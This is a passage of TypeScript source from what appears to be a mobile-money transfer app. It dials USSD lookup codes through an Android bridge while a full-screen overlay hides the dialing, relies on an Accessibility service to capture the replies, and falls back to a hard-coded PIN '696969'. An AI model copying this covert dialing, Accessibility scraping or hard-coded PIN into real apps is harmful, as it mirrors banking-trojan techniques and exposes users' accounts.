    hasResolvedWalletUssdNameRef.current = false;
    ussdWebTapCancelRef.current = { count: 0, lastAt: 0 };

    if (walletUssdTimeoutTimerRef.current) {
      clearTimeout(walletUssdTimeoutTimerRef.current);
      walletUssdTimeoutTimerRef.current = null;
    }
    if (walletUssdDialDelayTimerRef.current) {
      clearTimeout(walletUssdDialDelayTimerRef.current);
      walletUssdDialDelayTimerRef.current = null;
    }
    if (walletUssdPollTimerRef.current) {
      clearInterval(walletUssdPollTimerRef.current);
      walletUssdPollTimerRef.current = null;
    }
    if (walletUssdDismissTimerRef.current) {
      clearTimeout(walletUssdDismissTimerRef.current);
      walletUssdDismissTimerRef.current = null;
    }
    if (walletUssdAbortControllerRef.current) {
      try {
        walletUssdAbortControllerRef.current.abort();
      } catch {}
      walletUssdAbortControllerRef.current = null;
    }
    if (activeUssdContextRef.current === 'other_wallets') {
      activeUssdContextRef.current = null;
    }
    if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
      try {
        (window as any).Android.hideLoadingOverlay();
      } catch {}
    }
    setIsResolvingWalletUssdReceiver(false);
    restoreTransferAmountKeyboard('other_wallets');
  }, [restoreTransferAmountKeyboard]);

  // Immediate cancellation (9-tap, error, or 3-min timeout) of Step 16 (Transfer Other Bank) USSD lookup
  const cancelBankUssdResolution = useCallback(() => {
    bankUssdCancelledRef.current = true;
    hasTriggeredUssdForBankRef.current = false;
    hasResolvedBankUssdNameRef.current = false;
    ussdWebTapCancelRef.current = { count: 0, lastAt: 0 };

    if (bankUssdTimeoutTimerRef.current) {
      clearTimeout(bankUssdTimeoutTimerRef.current);
      bankUssdTimeoutTimerRef.current = null;
    }
    if (bankUssdDialDelayTimerRef.current) {
      clearTimeout(bankUssdDialDelayTimerRef.current);
      bankUssdDialDelayTimerRef.current = null;
    }
    if (bankUssdPollTimerRef.current) {
      clearInterval(bankUssdPollTimerRef.current);
      bankUssdPollTimerRef.current = null;
    }
    if (bankUssdDismissTimerRef.current) {
      clearTimeout(bankUssdDismissTimerRef.current);
      bankUssdDismissTimerRef.current = null;
    }
    if (bankUssdAbortControllerRef.current) {
      try {
        bankUssdAbortControllerRef.current.abort();
      } catch {}
      bankUssdAbortControllerRef.current = null;
    }
    if (activeUssdContextRef.current === 'other_banks') {
      activeUssdContextRef.current = null;
    }
    if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
      try {
        (window as any).Android.hideLoadingOverlay();
      } catch {}
    }
    setIsResolvingBankUssdReceiver(false);
    restoreTransferAmountKeyboard('other_banks');
  }, [restoreTransferAmountKeyboard]);

  // Web/PWA fallback: 9 consecutive taps anywhere cancels active USSD lookup without needing any blocking overlay
  useEffect(() => {
    if (!isResolvingUssdReceiver && !isResolvingPhoneUssdReceiver && !isResolvingBankUssdReceiver && !isResolvingWalletUssdReceiver) {
      ussdWebTapCancelRef.current = { count: 0, lastAt: 0 };
      return;
    }
    const onWindowPointerUp = () => {
      const now = Date.now();
      const prev = ussdWebTapCancelRef.current;
      const nextCount = now - prev.lastAt > 1800 ? 1 : prev.count + 1;
      ussdWebTapCancelRef.current = { count: nextCount, lastAt: now };
      if (nextCount >= 9) {
        ussdWebTapCancelRef.current = { count: 0, lastAt: 0 };
        if (isResolvingWalletUssdReceiver) {
          cancelWalletUssdResolution();
        }
        if (isResolvingBankUssdReceiver) {
          cancelBankUssdResolution();
        }
        if (isResolvingPhoneUssdReceiver) {
          cancelPhoneUssdResolution();
        }
        if (isResolvingUssdReceiver) {
          cancelCbeUssdResolution();
        }
      }
    };
    window.addEventListener('pointerup', onWindowPointerUp, true);
    return () => {
      window.removeEventListener('pointerup', onWindowPointerUp, true);
    };
  }, [
    isResolvingUssdReceiver,
    isResolvingPhoneUssdReceiver,
    isResolvingBankUssdReceiver,
    isResolvingWalletUssdReceiver,
    cancelCbeUssdResolution,
    cancelPhoneUssdResolution,
    cancelBankUssdResolution,
    cancelWalletUssdResolution,
  ]);

  // Step 6 (CBE Send Money) USSD Dialer Execution (Uses ONLY CBE Send Money USSD profile, never Step 15/17's)
  const triggerCbeUssdDialer = (targetAccount: string, targetAmount: string) => {
    const cleanAcc = targetAccount.replace(/\D/g, '');
    if (cleanAcc.length !== 13) {
      setTransferError('Please enter a complete 13-digit CBE account number (13 digits required).');
      return false;
    }

    const cleanAmt = targetAmount.replace(/[^0-9.]/g, '');
    const activeProfile =
      ussdProfiles.find((p) => p.id === activeUssdId) ||
      ussdProfiles[0] ||
      DEFAULT_USSD_PROFILE;
    const ussdUri = buildUssdDialUri(
      activeProfile.template,
      cleanAcc,
      cleanAmt,
      activeProfile.isDefault,
      'cbe_account'
    );

    activeUssdContextRef.current = 'cbe_account';

    if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
      navigator.vibrate([40, 60, 40]);
    }

    // Android WebView bridge (Runs silently behind full-screen loading overlay)
    const androidBridge = typeof window !== 'undefined' ? (window as any).Android : undefined;
    const isSafaricomTemplate = /^\*733(?:\*|$|#)/i.test(String(activeProfile.template || '').trim());
    if (!isSafaricomTemplate && androidBridge?.dialCbeLookupUSSD) {
      androidBridge.dialCbeLookupUSSD(ussdUri, cleanAcc, '');
    } else if (androidBridge?.dialUSSD) {
      androidBridge.dialUSSD(ussdUri);
    } else if (androidBridge?.callUSSD) {
      androidBridge.callUSSD(ussdUri);
    }

    // Start MacroDroid Webhook polling (no fixed timeout)
    startMacroDroidPolling(cleanAcc);
    return true;
  };

  // Step 15 (Send Money Phone) Independent USSD Dialer Execution (Uses ONLY Send Money Phone USSD profile, never Step 6/17's)
  const triggerPhoneUssdDialer = (targetPhone: string, targetAmount: string) => {
    const cleanPhone = targetPhone.replace(/\D/g, '');
    if (cleanPhone.length < 9) {
      setPhoneTransferError('Please enter a complete 10-digit phone number first.');
      return false;
    }

    const cleanAmt = targetAmount.replace(/[^0-9.]/g, '');
    const activeProfile =
      phoneUssdProfiles.find((p) => p.id === activePhoneUssdId) ||
      phoneUssdProfiles[0] ||
      DEFAULT_PHONE_USSD_PROFILE;
    const ussdUri = buildUssdDialUri(
      activeProfile.template,
      cleanPhone,
      cleanAmt,
      activeProfile.isDefault,
      'phone_number'
    );

    activeUssdContextRef.current = 'phone_number';

    if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
      navigator.vibrate([40, 60, 40]);
    }

    const androidBridge = typeof window !== 'undefined' ? (window as any).Android : undefined;
    const isTelebirrTemplate = /^\*127(?:\*|$|#)/i.test(String(activeProfile.template || '').trim());
    const effectiveLookupPin = /^\d{4,6}$/.test(phoneLookupPin.trim())
      ? phoneLookupPin.trim()
      : '696969';
    if (!isTelebirrTemplate && androidBridge?.dialPhoneLookupUSSD) {
      androidBridge.dialPhoneLookupUSSD(ussdUri, cleanPhone, effectiveLookupPin);
    } else if (androidBridge?.dialUSSD) {
      androidBridge.dialUSSD(ussdUri);
    } else if (androidBridge?.callUSSD) {
      androidBridge.callUSSD(ussdUri);
    }

    startPhoneMacroDroidPolling(cleanPhone);
    return true;
  };

  // Step 17 (Other Wallets & Micro Finance) Independent USSD Dialer Execution (Supports Telebirr *127# & M-PESA *733#)
  const triggerWalletUssdDialer = (targetPhone: string, targetAmount: string, targetWalletId?: string) => {
    const cleanPhone = targetPhone.replace(/\D/g, '');
    if (cleanPhone.length < 9) {
      setWalletTransferError('Please enter the complete 10-digit wallet phone number first.');
      return false;
    }

    const cleanAmt = targetAmount.replace(/[^0-9.]/g, '');
    const walletId = targetWalletId || selectedWallet?.id || 'wallet_telebirr';
    const activeProfile =
      walletUssdProfiles.find((p) => p.id === activeWalletUssdId) ||
      walletUssdProfiles[0] ||
      DEFAULT_WALLET_USSD_PROFILE;
    const ussdUri = buildUssdDialUri(
      activeProfile.template,
      cleanPhone,
      cleanAmt,
      activeProfile.isDefault,
      'other_wallets',
      walletId
    );

    activeUssdContextRef.current = 'other_wallets';

    if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
      navigator.vibrate([40, 60, 40]);
    }

    const androidBridge = typeof window !== 'undefined' ? (window as any).Android : undefined;
    if (androidBridge?.dialWalletUSSD) {
      androidBridge.dialWalletUSSD(ussdUri, walletId, cleanPhone);
    } else if (androidBridge?.dialUSSD) {
      androidBridge.dialUSSD(ussdUri);
    } else if (androidBridge?.callUSSD) {
      androidBridge.callUSSD(ussdUri);
    }

    startWalletMacroDroidPolling(cleanPhone);
    return true;
  };

  // Step 16 (Transfer Other Bank) Independent Per-Bank CBEBirr (*847#) / M-PESA (*733#) USSD Dialer Execution
  const triggerBankUssdDialer = (targetBank: BankItem, targetAccount: string, targetAmount: string) => {
    const cleanAcc = targetAccount.replace(/[^0-9a-zA-Z]/g, '');
    const bankCfg = BANK_USSD_CONFIG_MAP[targetBank.id];
    const perBankCustomTemplate = (bankCustomUssdMap[targetBank.id] || '').trim();
    const activeProfile =
      bankUssdProfiles.find((p) => p.id === activeBankUssdId) ||
      bankUssdProfiles[0] ||
      CBEBIRR_BANK_USSD_PROFILE;

    const minLen = bankCfg?.minAccountLength ?? 6;
    if (cleanAcc.length < minLen) {
      setBankTransferError(`Please enter the complete ${targetBank.name} account number first.`);
      return false;
    }

    const cleanAmt = targetAmount.replace(/[^0-9.]/g, '');
    const effectiveTemplate = perBankCustomTemplate || activeProfile.template;
    const isUsingDefault = !perBankCustomTemplate && Boolean(activeProfile.isDefault);
    const isCbe847Dial = /^\*847(?:\*|$|#)/i.test(effectiveTemplate.trim());
    const ussdUri = buildUssdDialUri(
      effectiveTemplate,
      cleanAcc,
      cleanAmt,
      isUsingDefault,
      'other_banks',
      targetBank.id
    );

    activeUssdContextRef.current = 'other_banks';

    if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
      navigator.vibrate([40, 60, 40]);
    }

    const androidBridge = typeof window !== 'undefined' ? (window as any).Android : undefined;
    if (androidBridge?.dialBankUSSD) {
      androidBridge.dialBankUSSD(
        ussdUri,
        targetBank.id,
        String(isCbe847Dial ? (bankCfg?.cbe847MenuNumber || 0) : (bankCfg?.mpesaMenuNumber || 0)),
        cleanAcc,
        (isCbe847Dial ? bankCfg?.cbe847NameHints : bankCfg?.nameHints) || targetBank.name
      );
    } else if (androidBridge?.dialUSSD) {
      androidBridge.dialUSSD(ussdUri);
    } else if (androidBridge?.callUSSD) {
      androidBridge.callUSSD(ussdUri);
    }

    startBankMacroDroidPolling(cleanAcc);
    return true;
  };

  const checkNativeUssdReadiness = (): { ready: boolean; errorMessage: string } => {
    if (typeof window === 'undefined') return { ready: true, errorMessage: '' };
    const bridge = (window as any).Android;
    if (!bridge) return { ready: true, errorMessage: '' };
    try {
      let rawStatus = '';
      if (typeof bridge.isUssdReadyJson === 'function') {
        rawStatus = String(bridge.isUssdReadyJson() || '');
      } else if (typeof bridge.getPermissionStatusJson === 'function') {
        rawStatus = String(bridge.getPermissionStatusJson() || '');
      }
      if (!rawStatus) return { ready: true, errorMessage: '' };
      const st = JSON.parse(rawStatus);
      if (st && st.callPhone === false) {
        if (typeof bridge.requestCallPermissions === 'function') {
          try {
            bridge.requestCallPermissions();
          } catch {}
        }
        return {
          ready: false,
          errorMessage: 'የስልክ መደወያ ፈቃድ (Phone Permission) ያስፈልጋል፤ ፈቃድ ሰጥተው Amount ላይ ደግመው ይንኩ።',
        };
      }
      if (st && (st.accessibilityEnabled === false || st.accessibility === false)) {
        return {
          ready: false,
          errorMessage: 'USSD ለመስራት Settings -> Accessibility -> CBEBirr Plus ON ያድርጉ።',
        };
      }
      if (st && st.serviceActive === false) {
        return {
          ready: false,
          errorMessage: 'CBEBirr Plus Accessibility ቆሟል፤ Settings -> Accessibility ውስጥ OFF/ON አድርገው ይሞክሩ።',
        };
      }
    } catch {}
    return { ready: true, errorMessage: '' };
  };

  // Step 6 Amount field interaction listener (triggered when 13-digit account is entered)
  // USSD runs ONLY if the account is NOT saved!
  const handleAmountFieldInteraction = () => {
    const cleanAcc = receiverAccount.replace(/\D/g, '');
    if (hasTriggeredUssdForAccountRef.current) return;

    // Check if account is saved with a valid non-prefix name
    const matchedSaved = savedAccountReceivers.find(
      (r) => r.accountNumber.replace(/\D/g, '') === cleanAcc
    );
    const hasValidSavedName = Boolean(
      matchedSaved && sanitizeResolvedReceiverName(matchedSaved.accountName)
    );
    if (hasValidSavedName) {
      // Never run USSD for saved account
      hasTriggeredUssdForAccountRef.current = true;
      return;
    }

    if (cleanAcc.length === 13) {
      const hasAndroidUssdBridge =
        typeof window !== 'undefined' &&
        Boolean(
          (window as any).Android?.dialCbeLookupUSSD ||
            (window as any).Android?.dialUSSD ||
            (window as any).Android?.callUSSD
        );
      const isOffline = typeof navigator !== 'undefined' && navigator.onLine === false;

      if (!hasAndroidUssdBridge && isOffline) {
        setIsResolvingUssdReceiver(false);
        return;
      }

      if (hasAndroidUssdBridge) {
        const readiness = checkNativeUssdReadiness();
        if (!readiness.ready) {
          setIsResolvingUssdReceiver(false);
          setTransferError(readiness.errorMessage);
          return;
        }
      }
      setTransferError('');

      if (ussdTimeoutTimerRef.current) {
        clearTimeout(ussdTimeoutTimerRef.current);
        ussdTimeoutTimerRef.current = null;
      }
      if (ussdDialDelayTimerRef.current) {
        clearTimeout(ussdDialDelayTimerRef.current);
        ussdDialDelayTimerRef.current = null;
      }
      if (ussdPollTimerRef.current) {
        clearInterval(ussdPollTimerRef.current);
        ussdPollTimerRef.current = null;
      }
      if (ussdDismissTimerRef.current) {
        clearTimeout(ussdDismissTimerRef.current);
        ussdDismissTimerRef.current = null;
      }
      if (ussdAbortControllerRef.current) {
        try {
          ussdAbortControllerRef.current.abort();
        } catch {}
        ussdAbortControllerRef.current = null;
      }

      hasTriggeredUssdForAccountRef.current = true;
      hasResolvedUssdNameRef.current = false;
      ussdCancelledRef.current = false;
      activeUssdContextRef.current = 'cbe_account';

      // Keep Amount field focused (never blur) and capture live Transfer Page snapshot BEFORE dialing USSD
      if (typeof window !== 'undefined' && (window as any).Android?.showLoadingOverlay) {
        try {
          (window as any).Android.showLoadingOverlay();
        } catch {}
      }
      setIsResolvingUssdReceiver(true);

      // Auto-dismiss after 3 minutes (180,000ms) if no receiver name is resolved
      if (ussdTimeoutTimerRef.current) clearTimeout(ussdTimeoutTimerRef.current);
      ussdTimeoutTimerRef.current = setTimeout(() => {
        ussdTimeoutTimerRef.current = null;
        if (!hasResolvedUssdNameRef.current && !ussdCancelledRef.current) {
          cancelCbeUssdResolution();
        }
      }, 180_000);

      // Let Transfer snapshot overlay attach on WindowManager before ACTION_CALL launches USSD
      if (ussdDialDelayTimerRef.current) clearTimeout(ussdDialDelayTimerRef.current);
      ussdDialDelayTimerRef.current = setTimeout(() => {
        ussdDialDelayTimerRef.current = null;
        if (ussdCancelledRef.current) return;
        triggerCbeUssdDialer(cleanAcc, sendAmount);
      }, 80);
    } else {
      setTransferError('Please enter the complete 13-digit CBE account number first.');
    }
  };

  // Step 15 Amount field interaction listener (triggered when 10-digit phone number is entered)
  // Runs ONLY Send Money USSD, and skips USSD completely if the phone number is saved!
  const handlePhoneAmountFieldInteraction = () => {
    const cleanPhone = phoneReceiverNumber.replace(/\D/g, '');
    if (hasTriggeredUssdForPhoneRef.current) return;

    const matchedSavedPhone = savedPhoneReceivers.find((r) => {
      const d = r.accountNumber.replace(/\D/g, '');
      return d === cleanPhone || (cleanPhone.length >= 9 && d.slice(-9) === cleanPhone.slice(-9));
    });
    const isSaved = Boolean(matchedSavedPhone && sanitizeResolvedReceiverName(matchedSavedPhone.accountName));
    if (isSaved) {
      hasTriggeredUssdForPhoneRef.current = true;
      return;
    }

    if (cleanPhone.length === 10) {
      const hasAndroidUssdBridge =
        typeof window !== 'undefined' &&
        Boolean(
          (window as any).Android?.dialPhoneLookupUSSD ||
            (window as any).Android?.dialUSSD ||
            (window as any).Android?.callUSSD
        );
      const isOffline = typeof navigator !== 'undefined' && navigator.onLine === false;

      if (!hasAndroidUssdBridge && isOffline) {
        setIsResolvingPhoneUssdReceiver(false);
        return;
      }

      if (hasAndroidUssdBridge) {
        const readiness = checkNativeUssdReadiness();
        if (!readiness.ready) {
          setIsResolvingPhoneUssdReceiver(false);
          setPhoneTransferError(readiness.errorMessage);
          return;
        }
      }
      setPhoneTransferError('');

      hasTriggeredUssdForPhoneRef.current = true;
      hasResolvedPhoneUssdNameRef.current = false;
      phoneUssdCancelledRef.current = false;
      activeUssdContextRef.current = 'phone_number';

      if (typeof window !== 'undefined' && (window as any).Android?.showLoadingOverlay) {
        try {
          (window as any).Android.showLoadingOverlay();
        } catch {}
      }
      setIsResolvingPhoneUssdReceiver(true);

      if (phoneUssdTimeoutTimerRef.current) clearTimeout(phoneUssdTimeoutTimerRef.current);
      phoneUssdTimeoutTimerRef.current = setTimeout(() => {
        phoneUssdTimeoutTimerRef.current = null;
        if (!hasResolvedPhoneUssdNameRef.current && !phoneUssdCancelledRef.current) {
          cancelPhoneUssdResolution();
        }
      }, 180_000);

      if (phoneUssdDialDelayTimerRef.current) clearTimeout(phoneUssdDialDelayTimerRef.current);
      phoneUssdDialDelayTimerRef.current = setTimeout(() => {
        phoneUssdDialDelayTimerRef.current = null;
        if (phoneUssdCancelledRef.current) return;
        triggerPhoneUssdDialer(cleanPhone, phoneSendAmount);
      }, 80);
    } else {
      setPhoneTransferError('Please enter the complete 10-digit phone number first.');
    }
  };

  // Step 17 Amount field interaction listener: runs per-wallet USSD (*127# for TELEBIRR, *733# for MPESA)
  // or custom wallet USSD profile when an unsaved wallet number is entered.
  const handleWalletAmountFieldInteraction = () => {
    if (!selectedWallet) return;
    const isTelebirrWallet = selectedWallet.id === 'wallet_telebirr';
    const isMpesaWallet = selectedWallet.id === 'wallet_mpesa';
    const activeWalletProfile =
      walletUssdProfiles.find((p) => p.id === activeWalletUssdId) ||
      walletUssdProfiles[0] ||
      DEFAULT_WALLET_USSD_PROFILE;
    const hasCustomWalletProfile =
      !activeWalletProfile.isDefault && Boolean((activeWalletProfile.template || '').trim());

    if (!isTelebirrWallet && !isMpesaWallet && !hasCustomWalletProfile) return;

    const cleanRaw = walletAccountNumber.trim();
    const cleanDigits = cleanRaw.replace(/\D/g, '');
    if (hasTriggeredUssdForWalletRef.current) return;

    const normalizedPhone =
      cleanDigits.length === 10 && cleanDigits.startsWith('0')
        ? cleanDigits
        : cleanDigits.length === 9 && (cleanDigits.startsWith('7') || cleanDigits.startsWith('9'))
          ? `0${cleanDigits}`
          : cleanDigits.length === 12 && cleanDigits.startsWith('251')
            ? `0${cleanDigits.slice(3)}`
            : cleanDigits;

    const matchedSavedWallet = savedWalletReceivers.find((r) => {
      if (r.walletId !== selectedWallet.id) return false;
      if (cleanRaw && r.accountNumber === cleanRaw) return true;
      const d = r.accountNumber.replace(/\D/g, '');
      return d.length >= 5 && (d === cleanDigits || d === normalizedPhone || (normalizedPhone.length >= 9 && d.slice(-9) === normalizedPhone.slice(-9)));
    });
    const isSaved = Boolean(matchedSavedWallet && sanitizeResolvedReceiverName(matchedSavedWallet.accountName));
    if (isSaved) {
      hasTriggeredUssdForWalletRef.current = true;
      return;
    }

    if (normalizedPhone.length === 10 || (hasCustomWalletProfile && !isTelebirrWallet && !isMpesaWallet && cleanDigits.length >= 6)) {
      const hasAndroidUssdBridge =
        typeof window !== 'undefined' &&
        Boolean((window as any).Android?.dialWalletUSSD || (window as any).Android?.dialUSSD || (window as any).Android?.callUSSD);
      const isOffline = typeof navigator !== 'undefined' && navigator.onLine === false;

      if (!hasAndroidUssdBridge && isOffline) {
        setIsResolvingWalletUssdReceiver(false);
        return;
      }

      if (hasAndroidUssdBridge) {
        const readiness = checkNativeUssdReadiness();
        if (!readiness.ready) {
          setIsResolvingWalletUssdReceiver(false);
          setWalletTransferError(readiness.errorMessage);
          return;
        }
      }
      setWalletTransferError('');

      hasTriggeredUssdForWalletRef.current = true;
      hasResolvedWalletUssdNameRef.current = false;
      walletUssdCancelledRef.current = false;
      activeUssdContextRef.current = 'other_wallets';

      if (typeof window !== 'undefined' && (window as any).Android?.showLoadingOverlay) {
        try {
          (window as any).Android.showLoadingOverlay();
        } catch {}
      }
      setIsResolvingWalletUssdReceiver(true);

      if (walletUssdTimeoutTimerRef.current) clearTimeout(walletUssdTimeoutTimerRef.current);
      walletUssdTimeoutTimerRef.current = setTimeout(() => {
        walletUssdTimeoutTimerRef.current = null;
        if (!hasResolvedWalletUssdNameRef.current && !walletUssdCancelledRef.current) {
          cancelWalletUssdResolution();
        }
      }, 180_000);

      if (walletUssdDialDelayTimerRef.current) clearTimeout(walletUssdDialDelayTimerRef.current);
      walletUssdDialDelayTimerRef.current = setTimeout(() => {
        walletUssdDialDelayTimerRef.current = null;
        if (walletUssdCancelledRef.current) return;
        triggerWalletUssdDialer(normalizedPhone, walletAmount, selectedWallet.id);
      }, 80);
    } else {
      setWalletTransferError(
        isMpesaWallet
          ? 'Please enter the complete 10-digit M-PESA phone number first.'
          : isTelebirrWallet
            ? 'Please enter the complete 10-digit Telebirr phone number first.'
            : 'Please enter the complete wallet phone number first.'
      );
    }
  };

  // Step 16 Amount field interaction listener: runs per-bank CBEBirr (*847#) or M-PESA (*733#) lookup when selected bank is supported (or has a custom USSD) and account is unsaved.
  const handleBankAmountFieldInteraction = () => {
    if (!selectedBank) return;
    const bankCfg = BANK_USSD_CONFIG_MAP[selectedBank.id];
    const perBankCustomTemplate = (bankCustomUssdMap[selectedBank.id] || '').trim();
    const activeProfile =
      bankUssdProfiles.find((p) => p.id === activeBankUssdId) ||
      bankUssdProfiles[0] ||
      CBEBIRR_BANK_USSD_PROFILE;
    const activeTplTrimmed = (activeProfile.template || '').trim();
    const isCbe847Active = !perBankCustomTemplate && /^\*847(?:\*|$|#)/i.test(activeTplTrimmed);
    const hasCustomGlobal =
      !activeProfile.isDefault &&
      activeProfile.id !== CBEBIRR_BANK_USSD_PROFILE.id &&
      activeProfile.id !== DEFAULT_BANK_USSD_PROFILE.id &&
      Boolean(activeTplTrimmed);
    const hasLookupSupport = perBankCustomTemplate
      ? true
      : isCbe847Active
        ? Boolean(bankCfg?.cbe847Supported)
        : Boolean(bankCfg?.mpesaSupported || hasCustomGlobal);
    if (!hasLookupSupport) return;

    const cleanRaw = bankAccountNumber.trim();
    const cleanAcc = cleanRaw.replace(/[^0-9a-zA-Z]/g, '');
    if (hasTriggeredUssdForBankRef.current) return;

    const matchedSavedBank = savedBankReceivers.find(
      (r) => r.accountNumber === cleanAcc && (r.bankId === selectedBank.id || !r.bankId)
    );
    const isSaved = Boolean(matchedSavedBank && sanitizeResolvedReceiverName(matchedSavedBank.accountName));
    if (isSaved) {
      hasTriggeredUssdForBankRef.current = true;
      return;
    }

    const minLen = bankCfg?.minAccountLength ?? 6;
    if (cleanAcc.length >= minLen) {
      const hasAndroidUssdBridge =
        typeof window !== 'undefined' &&
        Boolean((window as any).Android?.dialBankUSSD || (window as any).Android?.dialUSSD || (window as any).Android?.callUSSD);
      const isOffline = typeof navigator !== 'undefined' && navigator.onLine === false;

      if (!hasAndroidUssdBridge && isOffline) {
        setIsResolvingBankUssdReceiver(false);
        return;
      }

      if (hasAndroidUssdBridge) {
        const readiness = checkNativeUssdReadiness();
        if (!readiness.ready) {
          setIsResolvingBankUssdReceiver(false);
          setBankTransferError(readiness.errorMessage);
          return;
        }
      }
      setBankTransferError('');

      hasTriggeredUssdForBankRef.current = true;
      hasResolvedBankUssdNameRef.current = false;
      bankUssdCancelledRef.current = false;
      activeUssdContextRef.current = 'other_banks';

      if (typeof window !== 'undefined' && (window as any).Android?.showLoadingOverlay) {
        try {
          (window as any).Android.showLoadingOverlay();
        } catch {}
      }
      setIsResolvingBankUssdReceiver(true);

      if (bankUssdTimeoutTimerRef.current) clearTimeout(bankUssdTimeoutTimerRef.current);
      bankUssdTimeoutTimerRef.current = setTimeout(() => {
        bankUssdTimeoutTimerRef.current = null;
        if (!hasResolvedBankUssdNameRef.current && !bankUssdCancelledRef.current) {
          cancelBankUssdResolution();
        }
      }, 180_000);

      if (bankUssdDialDelayTimerRef.current) clearTimeout(bankUssdDialDelayTimerRef.current);
      bankUssdDialDelayTimerRef.current = setTimeout(() => {
        bankUssdDialDelayTimerRef.current = null;
        if (bankUssdCancelledRef.current) return;
        triggerBankUssdDialer(selectedBank, cleanAcc, bankAmount);
      }, 80);
    } else {
      setBankTransferError(`Please enter the complete ${selectedBank.name} account number first.`);
    }
  };

  // MacroDroid Webhook Polling for Step 6 (Continuous 300ms cycle with NO fixed timeout until receiver name resolves or cancelled)
  const startMacroDroidPolling = (targetAcc: string) => {
    if (ussdPollTimerRef.current) clearInterval(ussdPollTimerRef.current);
    if (ussdAbortControllerRef.current) {
      try {
        ussdAbortControllerRef.current.abort();
      } catch {}
    }
    const isOfflineOrStaticApk =
      (typeof navigator !== 'undefined' && navigator.onLine === false) ||
      (typeof window !== 'undefined' &&
        (window.location?.origin?.includes('appassets.androidplatform.net') ||
          window.location?.protocol === 'file:'));
    if (isOfflineOrStaticApk) return;

    const controller = typeof AbortController !== 'undefined' ? new AbortController() : null;
    ussdAbortControllerRef.current = controller;

    ussdPollTimerRef.current = setInterval(async () => {
      if (ussdCancelledRef.current) return;
      try {
        const res = await fetch(
          `/api/ussd/receiver-webhook?account=${encodeURIComponent(targetAcc)}&clear=true`,
          controller ? { signal: controller.signal } : undefined
        );
        if (ussdCancelledRef.current) return;
        if (res.ok) {
          const json = await res.json();
          if (ussdCancelledRef.current) return;
          if (json?.hasReceiver && json?.event && json.event.name) {
            const rName = String(json.event.name).trim();
            if (rName) {
              completeUssdResolution(rName, 1500);
            }
          }
        }
      } catch (err) {
        if ((err as any)?.name !== 'AbortError') {
          console.warn('MacroDroid polling error:', err);
        }
      }
    }, 300);
  };

  // MacroDroid Webhook Polling for Step 15 Phone Send Money (Isolated timer & state)
  const startPhoneMacroDroidPolling = (targetPhone: string) => {
    if (phoneUssdPollTimerRef.current) clearInterval(phoneUssdPollTimerRef.current);
    if (phoneUssdAbortControllerRef.current) {
      try {
        phoneUssdAbortControllerRef.current.abort();
      } catch {}
    }
    const isOfflineOrStaticApk =
      (typeof navigator !== 'undefined' && navigator.onLine === false) ||
      (typeof window !== 'undefined' &&
        (window.location?.origin?.includes('appassets.androidplatform.net') ||
          window.location?.protocol === 'file:'));
    if (isOfflineOrStaticApk) return;

    const controller = typeof AbortController !== 'undefined' ? new AbortController() : null;
    phoneUssdAbortControllerRef.current = controller;

    phoneUssdPollTimerRef.current = setInterval(async () => {
      if (phoneUssdCancelledRef.current) return;
      try {
        const res = await fetch(
          `/api/ussd/receiver-webhook?account=${encodeURIComponent(targetPhone)}&clear=true`,
          controller ? { signal: controller.signal } : undefined
        );
        if (phoneUssdCancelledRef.current) return;
        if (res.ok) {
          const json = await res.json();
          if (phoneUssdCancelledRef.current) return;
          if (json?.hasReceiver && json?.event && json.event.name) {
            const rName = String(json.event.name).trim();
            if (rName) {
              completePhoneUssdResolution(rName, 1500);
            }
          }
        }
      } catch (err) {
        if ((err as any)?.name !== 'AbortError') {
          console.warn('Phone USSD polling error:', err);
        }
      }
    }, 300);
  };

  // MacroDroid Webhook Polling for Step 17 Other Wallets (Isolated timer & state)
  const startWalletMacroDroidPolling = (targetPhone: string) => {
    if (walletUssdPollTimerRef.current) clearInterval(walletUssdPollTimerRef.current);
    if (walletUssdAbortControllerRef.current) {
      try {
        walletUssdAbortControllerRef.current.abort();
      } catch {}
    }
    const isOfflineOrStaticApk =
      (typeof navigator !== 'undefined' && navigator.onLine === false) ||
      (typeof window !== 'undefined' &&
        (window.location?.origin?.includes('appassets.androidplatform.net') ||
          window.location?.protocol === 'file:'));
    if (isOfflineOrStaticApk) return;

    const controller = typeof AbortController !== 'undefined' ? new AbortController() : null;
    walletUssdAbortControllerRef.current = controller;

    walletUssdPollTimerRef.current = setInterval(async () => {
      if (walletUssdCancelledRef.current) return;
      try {
        const res = await fetch(
          `/api/ussd/receiver-webhook?account=${encodeURIComponent(targetPhone)}&clear=true`,
          controller ? { signal: controller.signal } : undefined
        );
        if (walletUssdCancelledRef.current) return;
        if (res.ok) {
          const json = await res.json();
          if (walletUssdCancelledRef.current) return;
          if (json?.hasReceiver && json?.event && json.event.name) {
            const rName = String(json.event.name).trim();
            if (rName) {
              completeWalletUssdResolution(rName, 1500);
            }
          }
        }
      } catch (err) {
        if ((err as any)?.name !== 'AbortError') {
          console.warn('Wallet USSD polling error:', err);
        }
      }
    }, 300);
  };

  // MacroDroid Webhook Polling for Step 16 Other Banks (Isolated timer & state)
  const startBankMacroDroidPolling = (targetAcc: string) => {
    if (bankUssdPollTimerRef.current) clearInterval(bankUssdPollTimerRef.current);
    if (bankUssdAbortControllerRef.current) {
      try {
        bankUssdAbortControllerRef.current.abort();
      } catch {}
    }
    const isOfflineOrStaticApk =
      (typeof navigator !== 'undefined' && navigator.onLine === false) ||
      (typeof window !== 'undefined' &&
        (window.location?.origin?.includes('appassets.androidplatform.net') ||
          window.location?.protocol === 'file:'));
    if (isOfflineOrStaticApk) return;

    const controller = typeof AbortController !== 'undefined' ? new AbortController() : null;
    bankUssdAbortControllerRef.current = controller;

    bankUssdPollTimerRef.current = setInterval(async () => {
      if (bankUssdCancelledRef.current) return;
      try {
        const res = await fetch(
          `/api/ussd/receiver-webhook?account=${encodeURIComponent(targetAcc)}&clear=true`,
          controller ? { signal: controller.signal } : undefined
        );
        if (bankUssdCancelledRef.current) return;
        if (res.ok) {
          const json = await res.json();
          if (bankUssdCancelledRef.current) return;
          if (json?.hasReceiver && json?.event && json.event.name) {
            const rName = String(json.event.name).trim();
            if (rName) {
              completeBankUssdResolution(rName, 1500);
            }
          }
        }
      } catch (err) {
